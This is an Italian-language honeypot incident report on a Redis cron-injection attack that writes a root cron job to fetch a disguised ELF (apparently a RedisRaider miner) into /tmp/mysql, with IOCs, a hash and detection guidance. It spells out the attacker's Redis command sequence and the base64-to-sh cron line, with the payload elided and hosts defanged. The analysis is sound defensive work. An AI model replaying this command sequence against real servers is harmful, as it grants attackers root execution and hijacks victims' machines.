# 33 — Redis: iniezione cron `apache` → `/tmp/mysql` (compatibile con RedisRaider)

Catturato il 2026-12-12 11:34 UTC da `119.45.248[.]246` sulla porta Redis del sensore (senza autenticazione). Il binario finale **non è stato catturato**.

## 1. Sintesi

| | |
|---|---|
| Vettore | Redis `:6379` esposto, scrittura di un file di cron |
| Server payload | `hxxp://a[.]hbweb[.]icu:8080/uploads/2024-7/99636-5b0c-4999-b.png` (un ELF travestito da PNG) |
| Attribuzione | **compatibile** con RedisRaider (Datadog Security Labs, 2025-05-07): Go offuscato con Garble, XMRig incorporato, scansione di Redis. Si basa su sequenza di comandi e percorso `/tmp/mysql` coincidenti con il rapporto pubblico, **non** sul binario |

## 2. Campione

| File | SHA-256 | Dimensione |
|---|---|---|
| `beaed1fe5a4c3a60_redis_t.sh` | `beaed1fe5a4c3a6089cc4a4a02e87ebcfd7b0ffe4338cbf1302e9184ba82f1c5` | 480 B |

## 3. Sequenza di comandi Redis

1. `info server`, `config get dir`, `config get dbfilename` (ricognizione e salvataggio dei valori);
2. `config set stop-writes-on-bgsave-error no`;
3. `config set dir /etc/cron.d`, `config set dbfilename apache`;
4. `set t "<newline>*/1 * * * * root sh -c 'echo <base64>|base64 -d|sh'<newline>"`, `config set rdbcompression no`;
5. `bgsave`, poi `del t` e ripristino di `dir` e `dbfilename`.

Lo script decodificato scarica `hxxp://a[.]hbweb[.]icu:8080/uploads/2024-7/99636-5b0c-4999-b.png` in `/tmp/mysql` con `curl` o `wget`, lo rende eseguibile e lo avvia con `nohup`. Il cron gira ogni minuto come `root`.

## 4. Rilevamento

- YARA: [`yara/angel_hiroshima_redis.yar`](../../../../yara/angel_hiroshima_redis.yar), regola `Redis_Cron_Injection_Apache_Mysql`.
- Cerca nei log Redis la sequenza `config set dir /etc/cron.d` + `dbfilename apache`, e connessioni uscenti verso `a[.]hbweb[.]icu:8080`.

## 5. Limiti

Il server non è stato contattato (regola del progetto: nessun contatto con il C2). Senza il binario, la corrispondenza con RedisRaider resta un'ipotesi. L'IP sorgente `119.45.248[.]246` e il dominio non comparivano nei feed IOC precedenti.
